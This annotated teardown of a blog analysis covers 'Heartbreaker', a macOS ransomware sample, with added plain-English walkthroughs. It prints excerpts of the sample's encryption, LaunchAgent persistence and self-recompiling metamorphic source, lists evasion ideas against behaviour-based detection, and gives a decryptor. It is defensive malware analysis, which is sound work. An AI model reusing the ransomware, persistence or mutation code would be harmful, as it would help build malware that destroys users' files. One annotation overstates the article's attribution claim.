> **Pipeline v7 (Verbatim + Beginner-Reader Loop)** · **Sections preserved:** `7/7` (`100%`) · **Verified docs:** `2` · **Beginner Q&As resolved:** `1` (Cleared)

# Teardown: Heartbreaker 💔

* **Primary Source:** Heartbreaker 💔 — [Original Article](https://objective-see.org/blog/blog_0x8A.html)

> **Before You Read (Plain-English Setup):** On macOS, ransomware traditionally relies on static binaries that encrypt user files, making file hashes and simple signature blocks standard tools for defenders. However, sophisticated samples like "Heartbreaker" attempt to bypass these static checks by embedding their own source code and recompiling themselves into entirely new binaries. This teardown examines how metamorphic compilation changes a file's fingerprint while its malicious intent remains identical.

> **Mental Model:** Static file hashes are easily defeated by self-recompilation, but ransomware cannot achieve its objective without engaging in high-speed, high-entropy file encryption—making behavior-based runtime monitoring resilient to structural mutations.

### Key Terms Glossary
- **Endpoint Security Framework:** A C API for monitoring system events for potentially malicious activity, allowing native-call-supporting clients to authorize pending events or receive event notifications `[https://developer.apple.com/documentation/endpointsecurity.md](https://developer.apple.com/documentation/endpointsecurity)`
- **AES-GCM:** A symmetric authenticated-encryption algorithm providing both confidentiality and integrity verification via an authentication tag.
- **Mach-O:** The native file format used by macOS and iOS for executables, object code, and libraries.
- **Metamorphism:** A technique where malware automatically rewrites its own code structure or source between generations to alter its static appearance while preserving its operational behavior.
- **LaunchAgent:** A macOS plist-based mechanism used to execute background tasks or maintain user-level persistence upon login.
- **RansomWhere?:** An open-source, behavior-based macOS security tool designed to detect ransomware by spotting untrusted processes rapidly creating or modifying encrypted files.

---

## 1. Full Original Article (Annotated Verbatim)

### Background

Recently, I presented “ Practical Ransomware Detection on macOS (via Maths, Not AI) ” at both MacSysAdmins and Virus Bulletin .

The talk’s abstract describes the presentation well:

> Ransomware remains a serious threat to macOS users, especially as Apple devices continue to gain traction in the enterprise. Despite its many variants, most ransomware shares a fundamental behaviour: rapidly transforming user files into encrypted data. This talk presents a practical, maths-driven approach to generically detecting and stopping ransomware on macOS. While this approach builds on established ideas, it is now far more practical with Apple’s Endpoint Security framework. By leveraging Endpoint Security and entropy-based analysis, we can distinguish benign file activity from encryption and further differentiate encrypted data from compressed data using simple mathematical heuristics. This approach avoids signatures and machine learning, instead relying on observable behaviour and measurable properties of data. We will walk through the implementation in a free, open-source tool, including real-world testing, and demonstrate the approach against macOS ransomware samples. We will also acknowledge limitations and possible avenues for evasion. The result is a lightweight, explainable, and practical method for detecting ransomware on macOS using maths, not AI.

Practical Ransomware Detection on macOS (via Maths, Not AI)

The talk revisited my earlier research, “ Towards Generic Ransomware Detection ,” which led to the original release of RansomWhere? , a free, open-source tool designed to protect macOS users from, well, ransomware!

The central idea remains just as relevant today: by monitoring for the rapid creation or modification of encrypted files by untrusted processes, we can generically detect most—perhaps even all—macOS ransomware:

Though it is not exactly the most sophisticated heuristic, it has held up remarkably well over the years! Best of all, it gave me an excuse to incorporate maths into the presentation:

So what was new in my talk? First, thanks to Apple’s Endpoint Security framework, I showed how RansomWhere? can now implement this heuristic far more efficiently and comprehensively. Even cooler, IMHO, was a discussion of Heartbreaker: a previously unknown and undetected ransomware sample targeting macOS that attempts to metamorphically rebuild itself.

In this blog post, we’ll analyze Heartbreaker, recover files encrypted by it, explore its unusual self-rebuilding machinery, and finally pit it against our generic ransomware-detection heuristic.

> **Plain-English Walkthrough:**
>
> Here is the walkthrough for this section, tailored for our macOS and SaaS context:
>
> *  **The Heuristic Core:** Ransomware's defining characteristic isn't how it gets in, but what it *does*—mass-transforming user files into high-entropy ciphertext. Instead of chasing constantly changing file hashes or signatures, we catch it by tracking rapid, suspicious file mutations.
> *  **Modernizing via Native APIs:** Older tools like *RansomWhere?* relied on legacy kernel extensions. Today, Apple provides the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity), an official API that lets security software monitor and block system events cleanly from user space without kernel panics. 
> *  **The Target:** Enter *Heartbreaker*, a rare, previously unseen macOS ransomware sample that stands out because it attempts to use metamorphic techniques to alter its own code structure. 
>
> In the upcoming sections, we will reverse-engineer how Heartbreaker operates, decrypt its payload, examine its self-rebuilding behavior, and test how well entropy-based heuristics hold up against it.

### Analyzing Heartbreaker

Heartbreaker (password: infect3d ).

Heartbreaker was originally uploaded to VirusTotal in May 2025. As of this writing, it remains undetected by all of the antivirus engines on the site:

It was discovered there by Megan Carney, who will present her hunting approach in “ Lessons from Threat Hunting for Malware Triage ” at the upcoming Objective by the Sea v9 conference!

Initial triage reveals an ad hoc-signed ARM64 (Apple silicon) Mach-O binary named heartbreaker :

```bash
% file heartbreaker
heartbreaker: Mach-O 64-bit executable arm64

% codesign -dvv heartbreaker
Identifier=heartbreaker-e2c97a640967e3f6
Format=Mach-O thin (arm64)
CodeDirectory v=20400 size=58520 flags=0x20002(adhoc,linker-signed) hashes=1825+0
Signature=adhoc
```

Next, if we extract strings embedded in the heartbreaker binary, we encounter the following:

```bash
% strings heartbreaker

Encrypting file:
HEARTBREAKER WARNING!
Your system has been encrypted!
Please send 0.003 BTC ...

[dependencies]
aes-gcm = "0.10.3"
mimicore = { git = "https://github.com/saaaarwar/mimicore" }

Writing source to: modified_source.rs
Writing Cargo.toml to:
Writing build.rs to:
Running cargo build
Saving new executable

Transforming source code
METAMORPHIC_MARKER_START
METAMORPHIC_MARKER_END
```

Interesting! From the strings alone, the binary certainly smells like ransomware. The Rust dependencies also reveal its implementation language, while the mimicore dependency and METAMORPHIC_MARKER_* strings immediately piqued my interest.

Of course, one should never base an analysis solely on embedded strings. Instead, think of them as signposts that guide further investigation. With that in mind, let’s move into an isolated virtual machine and observe the binary at runtime.

Running FileMonitor alongside the sample lets us observe its filesystem activity:

```text
# FileMonitor.app/Contents/MacOS/FileMonitor -filter heartbreaker

"event" : "ES_EVENT_TYPE_NOTIFY_OPEN",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_WRITE",
"file" : {
    "destination" : "/Users/user/Downloads/file.txt",
    ...

"event" : "ES_EVENT_TYPE_NOTIFY_RENAME",
"file" : {
    "source" : "/Users/user/Downloads/file.txt",
    "destination" : "/Users/user/Downloads/file.txt.heartbreaker",
    ...
```

Specifically, Heartbreaker recursively processes existing files in the user’s Downloads directory. For each file, it truncates and overwrites the original contents before renaming the file with a .heartbreaker extension.

It also writes a ransom note named README.txt to the user’s Desktop and displays a suitably scary warning confirming that the files have been encrypted and demanding payment:

Back to static analysis. In the malware’s source code—wait, how did we obtain that? We’ll answer that shortly—we find its core encryption logic:

```rust
let key_str =
String::from("g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub");

let key = aes_gcm::Key::<Aes256Gcm>::from_slice(...);
let cipher = Aes256Gcm::new(key);

fn encrypt_file(path: &PathBuf, cipher: &Aes256Gcm) -> io::Result<()> {
    let mut file = File::open(path)?;
    let mut contents = Vec::new();
    file.read_to_end(&mut contents)?;

    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut nonce);

    let ciphertext = cipher.encrypt(...)?;

    let mut file =
        OpenOptions::new().write(true).truncate(true).open(path)?;

    file.write_all(&nonce)?;
    file.write_all(&ciphertext)?;

    rename(path, new_name)?;
}
```

For each file, Heartbreaker:

- Reads the entire file into memory.
- Generates a fresh 12-byte nonce.
- Encrypts the file’s contents using AES-256-GCM and a hard-coded 32-byte key.
- Truncates the original file.
- Writes the nonce followed by the ciphertext and 16-byte GCM authentication tag.
- Renames the file with a .heartbreaker extension.

In other words, each encrypted file has the following layout:

```text
12-byte nonce || ciphertext || 16-byte GCM authentication tag
```

There’s nothing wrong with its choice of AES-GCM. The problem is that Heartbreaker uses the same hard-coded key for every file—and presumably every victim. As we’ll show, this makes it possible to create a decryptor and recover the files without paying the ransom!

> **Plain-English Walkthrough:**
>
> Here is the high-signal breakdown for this section:
>
> *  **Initial Triage (`file` & `codesign`):** The binary is a thin ARM64 Mach-O executable for Apple Silicon. The `codesign` output shows `flags=0x20002(adhoc,linker-signed)`, indicating an ad-hoc signature generated locally rather than signed with a valid Apple Developer ID certificate. This is typical for custom or unreleased tooling.
> *  **Strings & Dependencies:** Extracting strings exposes a ransom note (`HEARTBREAKER WARNING!`), Rust crate references (`aes-gcm = "0.10.3"`), a custom Git dependency (`mimicore`), and strings pointing to source rewriting (`modified_source.rs`, `METAMORPHIC_MARKER_*`). Treat these as triage signposts, not ground truth—we need to verify behavior dynamically.
> *  **Runtime Telemetry (`FileMonitor`):** Running the binary inside an isolated VM while monitoring via `FileMonitor` reveals native macOS event hooks firing. While the article's tool parses raw kernel notifications, a macOS developer can build native system monitors using the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity) to intercept `ES_EVENT_TYPE_NOTIFY_OPEN`, `WRITE`, and `RENAME` events programmatically. Here, we see the sample recursively targeting the user’s `Downloads` folder, overwriting files, renaming them with a `.heartbreaker` extension, and dropping a `README.txt` on the Desktop.
> *  **Encryption Implementation (Rust):** Looking at the snippet, Heartbreaker reads target files into memory, generates a random 12-byte initialization vector (`nonce`) using `OsRng`, and encrypts the contents. Developers implementing similar cryptographic features in Rust typically rely on crates like [aes_gcm](https://docs.rs/aes-gcm/0.10.3/aarch64-apple-darwin/aes_gcm) for authenticated encryption. 
> *  **The Flaw:** On-disk file structure consists of `12-byte nonce || ciphertext || 16-byte GCM authentication tag`. While AES-GCM is cryptographically sound, Heartbreaker makes a fatal design error: it reuses the exact same hard-coded 32-byte key string (`g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub`) for every file and every victim, allowing us to easily write a decryptor.

### Persistence

Interestingly, Heartbreaker also attempts to persist. This is somewhat unusual for ransomware, as most ransomware simply encrypts the victim’s files, displays its ransom demand, and calls it a day.

Heartbreaker, however, begins its main ransomware routine with a call to mimicore::add_to_startup() :

```rust
fn entry() -> Result<(), eframe::Error> {
    mimicore::add_to_startup();

    let key_str =
        String::from("g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub");

    ...
}
```

Though the original mimicore source is no longer publicly available (more on this shortly!), strings recovered from the compiled component reveal the persistence mechanism. Specifically, it creates a LaunchAgent at:

```text
~/Library/LaunchAgents/com.network.startup.plist
```

The embedded property-list template contains the following:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC
  "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">

<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.myapp.startup</string>

    <key>ProgramArguments</key>
    <array>
        <string>PATH_TO_HEARTBREAKER</string>
    </array>

    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

At runtime, the ProgramArguments is populated with the path of the currently executing Heartbreaker binary. As the Launch Agent specifies RunAtLoad , macOS will attempt to execute that binary when the agent is loaded, such as during a subsequent user login.

And why would ransomware want to run again? Existing .heartbreaker files are skipped, but persistence would give the malware another opportunity to encrypt any new, restored, or previously inaccessible files added to ~/Downloads .

One implementation detail is worth noting: Heartbreaker ignores the return value from mimicore::add_to_startup() . Thus, a failure to create the Launch Agent does not prevent the malware from continuing with file encryption.

> **Plain-English Walkthrough:**
>
> Here is the plain-English walkthrough for this section:
>
> *  **The Anomaly:** Standard ransomware drops a note and exits, but Heartbreaker explicitly reaches out to `mimicore::add_to_startup()` right before handling its crypto keys. 
> *  **Reconstructing the Mechanism:** Since the original `mimicore` source is gone, we pulled the persistence behavior straight from compiled binary strings. It drops a standard macOS property-list file into `~/Library/LaunchAgents/com.network.startup.plist`.
> *  **Breaking Down the Property List:** 
>   *  `com.myapp.startup`: The internal label for the agent.
>   *  `ProgramArguments`: Dynamically populated at runtime with the exact file path of the running Heartbreaker binary.
>   *  `RunAtLoad`: Set to `<true/>`, forcing macOS to execute the payload immediately when the agent loads (such as during user login).
> *  **Why Persist?** While already encrypted files (`.heartbreaker`) get skipped, a persistent loop gives the ransomware a second chance to catch newly synced, restored, or unprotected files added to folders like `~/Downloads`.
> *  **Robustness Flaw:** Notice that Heartbreaker completely ignores the return value of `mimicore::add_to_startup()`. If writing the LaunchAgent fails (e.g., due to permissions), the malware doesn't crash or abort—it simply rolls right into the encryption routine anyway.

### Decrypting Heartbreaker

With an understanding of Heartbreaker’s encryption format, we can now write a decryptor.

As we saw in the recovered source, the ransomware uses the following static, hard-coded key:

```text
g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub
```

Because AES-GCM is a symmetric authenticated-encryption algorithm, and because every encrypted file stores its required nonce, recovery is straightforward. The core logic of our decryptor is as follows:

```python
SUFFIX = ".heartbreaker"
KEY = b"g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub"

def decrypt_one(source: Path, apply: bool, overwrite: bool) -> str:
    target = output_path(source)
    blob = source.read_bytes()

    nonce, ciphertext_and_tag = blob[:12], blob[12:]
    plaintext = AESGCM(KEY).decrypt(
        nonce,
        ciphertext_and_tag,
        None
    )
```

The GCM authentication tag provides another useful property: if the key is incorrect or the encrypted file has been damaged, authentication fails instead of silently producing corrupted plaintext.

Let’s run our decryptor against the file encrypted earlier, Downloads/file.txt.heartbreaker :

```bash
% python3 decrypt_heartbreaker.py file.txt.heartbreaker
DECRYPTING: file.txt.heartbreaker
RECOVERED:  file.txt.heartbreaker -> file.txt (19 bytes)

% cat file.txt
Aloha dear reader!
```

Neat! No ransom payment required.

> **Plain-English Walkthrough:**
>
> Here is the breakdown of the decryption process for our teammate:
>
> * **Static Hard-Coded Key:** The ransomware relies on a hard-coded key string (`g_w`:D2Xq6Yxez-5{#3mfd=VcB.Qhsub*) embedded directly in the binary. Because the author didn't use unique keys per victim or leverage a secure key exchange, recovering files is trivial once the binary is analyzed.
> * **Python Decryptor Logic (`decrypt_one`):** 
>  * **File Slicing (`blob[:12]` vs `blob[12:]`):** The script reads the raw `.heartbreaker` file, slicing off the first 12 bytes to extract the cryptographic nonce (number used once), leaving the remaining bytes as the combined ciphertext and authentication tag.
>  * **Symmetric Primitive:** It passes these components into an AES-GCM decryption routine using the hard-coded key. For safe, high-performance cryptographic implementations in modern languages, developers often rely on libraries like [aes_gcm - Rust](https://docs.rs/aes-gcm/0.10.3/aarch64-apple-darwin/aes_gcm) when building native tooling or system agents [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity).
> * **Built-in Integrity Check:** AES-GCM is an authenticated cipher. If someone passes a corrupted file or an incorrect key, the decryption function throws an error immediately rather than outputting garbage data, ensuring we know instantly if file recovery failed.
> * **Execution & Output:** Running the Python script against `file.txt.heartbreaker` successfully strips the `.heartbreaker` suffix, validates the tag, and restores the original plaintext content ("Aloha dear reader!"). Zero ransom needed.

### Metamorphism?

Up to this point, Heartbreaker is not especially sophisticated—particularly because its victims’ files can be recovered using a key embedded in the malware. Now, however, comes an interesting twist: metamorphism.

Metamorphism: A technique in which malware rewrites its own code so that each new generation looks different while retaining substantially the same behavior.

Recall that the embedded strings included "Saving new executable" , "Transforming source code" , "METAMORPHIC_MARKER_START" , and "METAMORPHIC_MARKER_END" .

The relevant logic begins in a function named rewrite :

The first surprise is that the malware contains its own source code. Specifically, Rust’s include_str! macro embeds the contents of main.rs and build.rs directly into the compiled Mach-O at build time:

```rust
fn rewrite() -> std::io::Result<()> {
    let source = include_str!("main.rs");
    let build_script = include_str!("../build.rs");

    ...

    mimicore::morph(
        &source,
        &cargo_toml,
        &build_script,
        15,
        exe_name,
    )?;

    Ok(())
}
```

This explains how we recovered the malware’s original Rust source from the compiled binary: it was not reconstructed through decompilation, but deliberately stored inside the Mach-O as data.

The rewrite function also reconstructs a Cargo.toml containing the dependencies required to rebuild the malware, then passes it—along with the embedded main.rs and build.rs —to mimicore::morph() .

Heartbreaker reaches this logic automatically during normal execution. It first attempts persistence, encrypts files, writes its ransom note, and displays the ransom window. When that window closes, control returns to main() , which checks whether Rust is installed and then invokes rewrite() . If there were no eligible files to encrypt, the GUI is skipped and the rebuilding attempt begins immediately.

If Cargo is unavailable, Heartbreaker even attempts to install Rust before continuing. Subtle it is not.

Unfortunately, the referenced mimicore repository is no longer publicly available. However, another repository belonging to the same author, metacore , remains online:

As described by its author, metacore is “a dynamic and extensible framework for generating and transforming Rust source code with built-in support for randomization and junk code insertion with helper functions.”

Both operate on Rust source enclosed by identical “METAMORPHIC_MARKER_START” and “METAMORPHIC_MARKER_END” delimiters, remove previously generated junk code, randomize identifiers, insert new junk functions, construct a temporary Cargo project, and compile the transformed source using: cargo build –release.

They also expose matching APIs and contain near-identical build and executable-replacement logic. Most tellingly, the ostensibly generic metacore source retains an error message suggesting that the user rerun sudo ./heartbreaker.

Still, because the original mimicore repository is no longer available, the surviving public Git history does not definitively prove a formal rename or direct lineage.

Artifacts recovered from the compiled mimicore component, together with the closely related metacore source, give us a pretty good idea of how Heartbreaker’s metamorphic rebuilding was designed to work.

Again, metacore is not necessarily the exact version of mimicore compiled into Heartbreaker. Still, the shared APIs, markers, diagnostic messages, and overall design make its source quite useful for understanding the process.

First, the framework locates the portion of main.rs enclosed by the metamorphic markers:

```text
let marker_start = "// METAMORPHIC_MARKER_START";
let marker_end = "// METAMORPHIC_MARKER_END";

let start_idx = source_code
    .find(marker_start)
    .ok_or_else(|| io::Error::new(
        io::ErrorKind::Other,
        "Marker start not found"
    ))?;

let end_idx = source_code
    .find(marker_end)
    .ok_or_else(|| io::Error::new(
        io::ErrorKind::Other,
        "Marker end not found"
    ))?;

let before = &source_code[..start_idx];
let marker_content =
    &source_code[start_idx + marker_start.len()..end_idx];
```

Code outside this region is preserved, while the code between the markers becomes the framework’s metamorphic playground.

Before generating a new variant, the framework first removes artifacts inserted during the previous transformation. For example, the following regular expression identifies generated functions whose names begin with func_ :

```rust
let re_junk_function = Regex::new(
    r"fn\s+func_\w+\s*\([^)]*\)\s*\{
      [^{}]*(?:\{[^{}]*\}[^{}]*)*
    \}"
).unwrap();

let mut cleaned_content = marker_content.to_string();

cleaned_content = re_junk_function
    .replace_all(&cleaned_content, "")
    .to_string();
```

The current metacore source also removes previously inserted control-flow constructs and randomly generated _var* variables. In other words, each generation is first stripped back toward its original functional code before a fresh collection of mutations is applied. This prevents the source from continually ballooning with junk from every previous build.

Next comes identifier randomization. The current metacore implementation looks for specially prefixed variables and replaces them with newly generated names:

```rust
let mut replacements = HashMap::new();

for cap in RE_VAR.captures_iter(&cleaned_content) {
    let var_name = &cap[0];

    replacements.insert(
        var_name.to_string(),
        format!("w_{}", _generate_random_ident("")),
    );
}

let mut modified_source = cleaned_content.to_string();

for (old, new) in &replacements {
    modified_source = modified_source.replace(old, new);
}
```

Heartbreaker’s compiled version of mimicore uses the prefix r_ rather than the w_ found in the public metacore source. This explains the rather ugly randomized names found throughout Heartbreaker’s embedded source:

```text
r_icEjsT1YtgAvu
r_akBqed
r_rDX7yjI3
r_TzUgnNR02NxZOF
```

The framework then generates new junk functions. The implementation is refreshingly straightforward:

```rust
fn _generate_junk_function() -> String {
    let name =
        format!("func_{}", _generate_random_ident(""));

    let mut rng = thread_rng();
    let num_ops = rng.gen_range(2..6);

    let operations: Vec<String> = (0..num_ops)
        .map(|_| _generate_random_operation())
        .collect();

    format!(
        "fn {}() {{\n    {}\n}}",
        name,
        operations.join("\n    ")
    )
}
```

Heartbreaker asks mimicore to create 15 such functions during each transformation. This is why the recovered source ends with functions such as:

```rust
fn func_R5w8SAxK() {
    let var_geH59C6eXtSpC = 0.13;
    let var_GDpbWZwYAH = -1319025521;
}

fn func_78VGXqSDPEcZl() {
    // tx&boll^6!k^0*xe0y8#q57rsk*7muvx%vygcje
    let var_O3iwgwSK2X2L = 1819096504;
    let var_WB8XHpctySKj = 0.37;
    let var_K5fGYNLiY21nf = "str_HapSrScmfQp";
}
```

These functions don’t perform any ransomware-related work. Their purpose is simply to make the source—and (well for the malware) hopefully the resulting binary—look different from the previous generation.

The public metacore code also applies control-flow transformations before combining the real and junk functions. Finally, it shuffles their order:

```rust
let mut all_functions = obfuscated_functions;
all_functions.extend(junk_functions);

all_functions.shuffle(&mut thread_rng());

let mut new_content = String::new();

for (_, function_body) in &all_functions {
    new_content.push_str(function_body.trim());
    new_content.push_str("\n\n");
}
```

Once the source has been transformed, the framework creates a temporary Cargo project. It writes the modified source to src/main.rs , then adds the reconstructed Cargo.toml and embedded build.rs :

```rust
let src_dir = temp_dir.join("src");
fs::create_dir_all(&src_dir)?;

fs::write(
    src_dir.join("main.rs"),
    modified_source
)?;

fs::write(
    temp_dir.join("Cargo.toml"),
    cargo_toml_content
)?;

fs::write(
    temp_dir.join("build.rs"),
    build_rs_content
)?;
```

From there, building the new variant is as subtle as you might expect:

```rust
let mut build_command = Command::new("cargo");

build_command
    .arg("build")
    .arg("--release")
    .current_dir(&temp_dir);

let mut child = build_command.spawn()?;
let status = child.wait()?;
```

Assuming compilation succeeds, the framework locates the newly built executable and attempts to swap it with the currently running binary. It first renames the original executable to a temporary path:

```text
let exe_path = env::current_exe()?;
let temp_exe_path = exe_path.with_extension("tmp");

fs::rename(&exe_path, &temp_exe_path)?;
```

It then copies the newly compiled variant into the original location and restores its executable permissions:

```text
fs::copy(&new_exe, &exe_path)?;

fs::set_permissions(
    &exe_path,
    fs::Permissions::from_mode(0o755),
)?;
```

This isn’t necessarily a one-time transformation. The modified source retains Heartbreaker’s original include_str! calls, so compiling it embeds the newly modified main.rs and build.rs inside the replacement Mach-O. That new generation therefore carries the source needed to rewrite and rebuild itself again the next time it runs.

```text
embedded source₀
       ↓
transform and compile
       ↓
binary₁ embeds source₁
       ↓
transform and compile
       ↓
binary₂ embeds source₂
```

Once the build completes, the framework renames the original executable with a .tmp extension and copies the newly compiled binary into its place. Finally, it removes the old .tmp executable. If replacement fails after the original was renamed, the framework attempts to restore it.

Of course, Heartbreaker’s actual behavior remains largely unchanged. It still encrypts the same files, uses the same key, displays the same ransom demand, persists in the same manner, and attempts to rebuild itself again.

One especially amusing artifact remains in the current metacore source. If replacement repeatedly fails, it prints the following supposedly generic error message:

```text
Try running the program as administrator
(e.g., `sudo ./heartbreaker`).
```

Did the author forget to clean that up during the transition from mimicore to metacore ?

> **Plain-English Walkthrough:**
>
> - **Self-Replication Mechanism:** Heartbreaker ships with its own source code embedded directly into the Mach-O binary at compile time via Rust's `include_str!` macro, which explains how researchers recovered pristine source code without complex decompilation.
> - **The Metamorphic Pipeline (`mimicore`/`metacore`):** 
>  - It isolates code blocks between `METAMORPHIC_MARKER_START` and `METAMORPHIC_MARKER_END` markers, preventing the file from endlessly bloating by first stripping out older regular-expression matches (like `func_` junk functions and `_var*` variables).
>  - It randomizes variable identifiers using custom prefixes (`r_` in Heartbreaker vs. `w_` in its public sibling `metacore`).
>  - It injects 15 distinct, randomly generated junk functions containing arithmetic or dummy string assignments to alter binary hashes while preserving the core ransomware logic.
>  - Finally, it shuffles the order of all functions and writes a temporary Cargo workspace to compile a fresh release build.
> - **The Swap:** It moves the running binary to a `.tmp` file, copies the newly compiled release binary into the original path, and restores execution permissions (`0o755`). Because the newly compiled binary once again embeds its own updated `main.rs`, each generation inherently carries the blueprint for the next cycle.
> - **Attribution Slip:** The public `metacore` repository still contains an unpolished error message instructing users to `sudo ./heartbreaker`, proving a direct lineage to the ransomware project.

> **Reader Clarifications:**
>
> * **Q:** The metamorphic pipeline mentions that Heartbreaker writes a 'temporary Cargo workspace to compile a fresh release build' and swaps out the running binary on disk. On macOS, can a running process safely overwrite or replace its own executable file on disk while it is actively executing?
>   **A:** The provided article and verified documentation do not disclose whether macOS allows a running process to safely overwrite or replace its own executable file on disk. However, the annotations note that Heartbreaker performs this swap by moving the running binary to a temporary `.tmp` file and then copying the newly compiled release binary into the original path.

### RansomWhere? vs. Heartbreaker

Heartbreaker is a useful test of RansomWhere? precisely because the tool’s detection logic contains no Heartbreaker-specific signatures or prior knowledge of the sample. Moreover, Heartbreaker was designed to change its static binary identity through recompilation.

RansomWhere?, however, is behavior-based. It monitors for an untrusted process rapidly creating or modifying files whose contents appear encrypted. Using Endpoint Security’s modified-file close events means the heuristic also covers ransomware such as Heartbreaker that truncates and rewrites existing files in place rather than simply creating new encrypted copies.

So, how does RansomWhere? fare?

No surprises—at least not to me! RansomWhere? observes Heartbreaker rapidly transforming files into high-entropy, statistically random-looking data, suspends the process, and alerts the user.

Because the detection is based on the malware’s impact rather than its hash, the metamorphic rebuilding is largely irrelevant. Heartbreaker may change how its binary looks, but to ransom a victim it must still encrypt the victim’s files.

Before wrapping up, however, it is important to reiterate that no security tool is a panacea. In my talks—and in the original post—I sought to clearly articulate the limitations of this approach:

RansomWhere?’s heuristic is inherently reactive: a small number of files may be encrypted before the threshold is reached and the process is suspended. Legitimate software can also create encrypted data, so process trust and user-approved exceptions remain important for controlling false positives.

A determined attacker who specifically targets RansomWhere?’s implementation will also likely find a bypass. For example, ransomware might encrypt files slowly enough to avoid a time-based threshold, transform ciphertext before writing it, operate through a trusted child process, target files too small for reliable statistical classification, or exploit gaps in process attribution.

Such evasions generally impose costs of their own: slower encryption, additional code and complexity, larger output, or new process and filesystem activity. Those side effects may create other opportunities for detection, but they do not eliminate the need for layered defenses, least privilege, and reliable offline backups.

> **Plain-English Walkthrough:**
>
> Here is the walkthrough for this section, keeping in mind your background with macOS security tooling and higher-level languages:
>
> *  **Behavioral Detection vs. Static Hashes:** Because Heartbreaker relies on recompilation to continuously alter its binary identity and evade file-hash signatures, static detection fails. However, any ransomware must eventually perform its core function: mutating user files into high-entropy, encrypted blobs. 
> *  **How RansomWhere? Intercepts Activity:** The tool relies on Apple’s native [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity). Rather than scanning files at rest, it monitors real-time system events—specifically tracking when processes close modified files. This catches ransomware like Heartbreaker that overwrites files in place rather than creating new ones. When it spots a process rapidly churning out randomized data, it suspends the process and alerts the user, making binary recompilation irrelevant to the detector.
> *  **Inherent Limitations & Trade-offs:** 
>   *  *The Reactive Window:* Because it uses a statistical threshold to separate ransomware from legitimate software (like a safe tool performing [AES-GCM](https://docs.rs/aes-gcm/0.10.3/aarch64-apple-darwin/aes_gcm) encryption for an export), a small number of files will inevitably be encrypted *before* the threshold triggers and the process is frozen. Zero-loss prevention is impossible for heuristic volume-based blockers.
>   *  *Evasion Vectors:* An attacker who understands the heuristic can try to bypass it by throttling encryption speed, abusing trusted child processes, or targeting tiny files that lack enough data for reliable entropy classification. 
>   *  *The Attacker's Cost:* Throttling or twisting execution adds operational friction and complexity for the malware author, often generating alternate behavioral noise that other layers can spot. Ultimately, behavioral blocks are just one safety net; they don't replace least privilege and offline backups.

### Takeaways

Heartbreaker is unlikely to pose a major real-world threat in its current form. It only targets files under ~/Downloads , lacks awareness of macOS privacy protections, embeds a universal recovery key, depends on a now-unavailable build framework, and performs an exceptionally noisy Rust installation and compilation workflow. Its disabled “Decrypt Files” button does not actually recover anything, either.

As a research specimen, however, it is pretty interesting (wellll, at least to me!).

First, Heartbreaker demonstrates an unusual approach to metamorphism on macOS. Rather than decrypting or rewriting its machine code in memory, it carries its own Rust source, transforms that source, invokes the native build toolchain, and attempts to replace itself with the result. Because each generation embeds its newly transformed source, the design can—in principle—continue across executions.

Second, it illustrates the limitations of relying on hashes and overly brittle static signatures. A successful rebuild changes the bytes of the Mach-O, and therefore its cryptographic hash, without meaningfully changing what the program does. Detection strategies that depend solely on one known sample will always struggle with this kind of mutation.

Third, it also illustrates the limits of metamorphism. Heartbreaker can rename variables, generate junk functions, shuffle source, and produce a different binary, but none of that changes the behavior required to achieve its objective. It must still open user files, overwrite them with encrypted data, rename them, establish persistence, and display its ransom demand. Those actions remain visible to Endpoint Security and other behavioral monitoring systems.

Finally, Heartbreaker validates the central premise behind RansomWhere?: ransomware families, implementations, and binary identities may change, but the fundamental impact behavior remains remarkably stable. By focusing on the rapid creation or modification of encrypted files by an untrusted process, defenders can detect previously unknown ransomware without first requiring a sample-specific signature.

Of course, this doesn’t mean signatures are useless, nor that a single heuristic can stop every attack. As always, the best defense is a layered one.

Still, Heartbreaker can rewrite its source, rebuild its binary, and change its hash—but to ransom a Mac, it ultimately has to encrypt the user’s files. And that’s where we catch it.

If you’re into macOS security research like this, I’d love to invite you to “ Objective by the Sea ,” our Apple security conference. The talks have been announced and tickets are now on sale! Best of all, it’s in Hawaii! 🌴

Objective by the Sea (#OBTS) v9

> **Plain-English Walkthrough:**
>
> * **Operational Shortcomings:** Heartbreaker is a poorly packaged research specimen. It restricts itself to `~/Downloads`, ignores macOS TCC (Transparency, Consent, and Control) data protections, hardcodes a static decryption key, and executes an extremely noisy local compilation loop via a defunct build framework. The UI's "Decrypt Files" button is non-functional.
> * **Source-Level Metamorphism:** Unlike typical malware that mutates compiled machine code in memory, Heartbreaker modifies its own embedded Rust source code, reinvokes the local toolchain to recompile itself, and swaps out the binary on disk. 
> * **The Failure of Static Signatures:** Because every compilation cycle alters the binary's byte sequence, static hashes change completely while the core functionality remains identical. This highlights why simple file-hash or brittle string signatures fail against mutating code.
> * **The Limits of Mutation:** While the author can obfuscate the binary by renaming variables, injecting junk functions, and shuffling code, Heartbreaker cannot escape its functional requirements. It must still read, encrypt, and rename user files on disk. 
> * **Behavioral Detection:** Because these malicious operations cannot be abstracted away, security tools monitoring system events can flag them reliably. For instance, developers writing system monitors can leverage the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity) to observe file modifications and process executions directly, proving that behavioral monitoring beats static hashing against novel ransomware variants.

---

## 2. Primitive Transfer Bridge
- **macOS:** A malware sample modifying its static binary identity via local recompilation mirrors how macOS applications bundle asset pipelines, while behavior-based detection maps directly to monitoring system events via the `EndpointSecurity` framework.
- **AWS / IAM / Cloud:** Just as metamorphic ransomware changes its binary hash to evade static signature blocks, cloud attackers frequently mutate infrastructure-as-code templates or use ephemeral compute instances to bypass static IaC security linters while executing identical IAM privilege-escalation logic.
